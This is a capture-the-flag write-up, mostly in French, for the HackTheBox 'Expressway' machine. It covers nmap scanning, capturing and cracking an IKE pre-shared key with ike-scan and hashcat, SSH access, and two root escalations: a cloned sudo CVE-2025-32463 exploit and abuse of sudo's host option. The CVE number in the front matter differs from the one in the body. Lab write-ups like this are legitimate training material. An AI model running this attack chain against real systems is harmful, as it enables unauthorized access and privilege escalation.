---
description: >-
  Expressway HackTheBox Easy Linux machine writeup covering Knowledge about enumerating and exploiting the IKE service, Linux system enumeration, and Exploiting CVE-2025-32462, with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Expressway HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Expressway" %}

{% hint style="warning" %}
**Skills:**

* Knowledge about enumerating and exploiting the IKE service
* Linux system enumeration
* Exploiting CVE-2025-32462
{% endhint %}

#### **Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (52).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (53).png" alt="" width="563"><figcaption></figcaption></figure>

#### **Recherche des ports ouverts avec Nmap :**

La première étape consiste à identifier les services exposés. Nous effectuons un balayage rapide des ports TCP et UDP.

#### Scan TCP

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.129.238.52 -oG allPort
```

#### Scan UDP

```bash
nmap -sU --top-ports 100 --open -vvv -n 10.129.238.52 -oG allPortsUDP
```

<figure><img src="../../../.gitbook/assets/image (54).png" alt=""><figcaption></figcaption></figure>

#### Scan des versions et services

Après avoir identifié les ports, nous approfondissons les recherches sur les services spécifiques :

* TCP : Port 22 (SSH)
* UDP : Ports 68, 69 (TFTP), 500 (ISAKMP/VPN), 4500 (IPsec-NAT-T)

```bash
nmap -sCV -p22 10.129.238.52 -oN targeted
```

```bash
nmap -sUCV -p 68,69,500,4500 10.129.238.52 -oN targetedUDP
```

<figure><img src="../../../.gitbook/assets/image (55).png" alt=""><figcaption></figcaption></figure>

### Intrusion : Exploitation IKE (VPN)

Le port 500 UDP indique un service d'échange de clés (IKE). Nous tentons de capturer le Pre-Shared Key (PSK) en utilisant le mode agressif.

#### Identification de l'ID

Nous utilisons `ike-scan` pour vérifier si le mode agressif est activé :.

```bash
sudo ike-scan -A 10.129.238.52
```

* Résultat : Handshake réussi. ID détecté : `ike@expressway.htb`.

#### Capture et cassage du Hash PSK

<figure><img src="../../../.gitbook/assets/image (56).png" alt=""><figcaption></figcaption></figure>

```bash
sudo ike-scan -A -id ike@expressway.htb --pskcrack=expressway.psk 10.129.238.52
```

Nous extrayons le hash pour tenter une attaque par force brute avec le dictionnaire `rockyou.txt`.

```bash
hashcat expressway.psk /usr/share/wordlists/rockyou.txt
```

* Identifiants obtenus : `ike` : `freakingrockstarontheroad`

<figure><img src="../../../.gitbook/assets/image (57).png" alt=""><figcaption></figcaption></figure>

#### Accès Initial

Connexion via SSH avec les identifiants trouvés :

```bash
ssh ike@10.129.238.52
```

## Escalade de privilèges

Deux vecteurs ont été confirmés pour élever les privilèges au rang de root.

### Méthode 1 : CVE-2025-32463 (Vulnerability Sudo)

En vérifiant la version de sudo avec `sudo -V`, nous constatons que la version est la 1.9.17, qui est vulnérable.

{% embed url="https://github.com/MohamedKarrab/CVE-2025-32463" %}

<figure><img src="../../../.gitbook/assets/image (58).png" alt=""><figcaption></figcaption></figure>

1. Clonage de l'exploit :

```bash
git clone https://github.com/MohamedKarrab/CVE-2025-32463.git
cd CVE-2025-32463
```

Exécution des scripts de compilation et d'exploitation :

```bash
./mkall-dynamic.sh
./get_root.sh
```

<figure><img src="../../../.gitbook/assets/image (60).png" alt=""><figcaption></figcaption></figure>

### Méthode 2 : Abus du groupe Proxy et Hostnames

En auditant les groupes de l'utilisateur, nous voyons que nous appartenons au groupe proxy. Nous recherchons les fichiers associés :

<figure><img src="../../../.gitbook/assets/image (61).png" alt=""><figcaption></figcaption></figure>

En examinant les logs de Squid (`/var/log/squid/access.log.1`)

```bash
find / -group proxy 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (62).png" alt=""><figcaption></figcaption></figure>

Nous découvrons un sous-domaine interne : `offramp.expressway.htb`.

```bash
cat /var/log/squid/access.log.1 | grep httpp
```

<figure><img src="../../../.gitbook/assets/image (63).png" alt=""><figcaption></figcaption></figure>

En vérifiant les politiques sudo pour ce domaine spécifique, nous découvrons que nous avons des permissions totales :

```bash
sudo -h offramp.expressway.htb -l
```

Résultat : Nous pouvons exécuter n'importe quelle commande en tant que root dans ce contexte d'hôte.

<figure><img src="../../../.gitbook/assets/image (66).png" alt=""><figcaption></figcaption></figure>

**Exécution finale pour Root :**

```bash
sudo -h offramp.expressway.htb /bin/bash
```

<figure><img src="../../../.gitbook/assets/image (67).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (65).png" alt="" width="524"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (64).png" alt="" width="389"><figcaption></figcaption></figure>
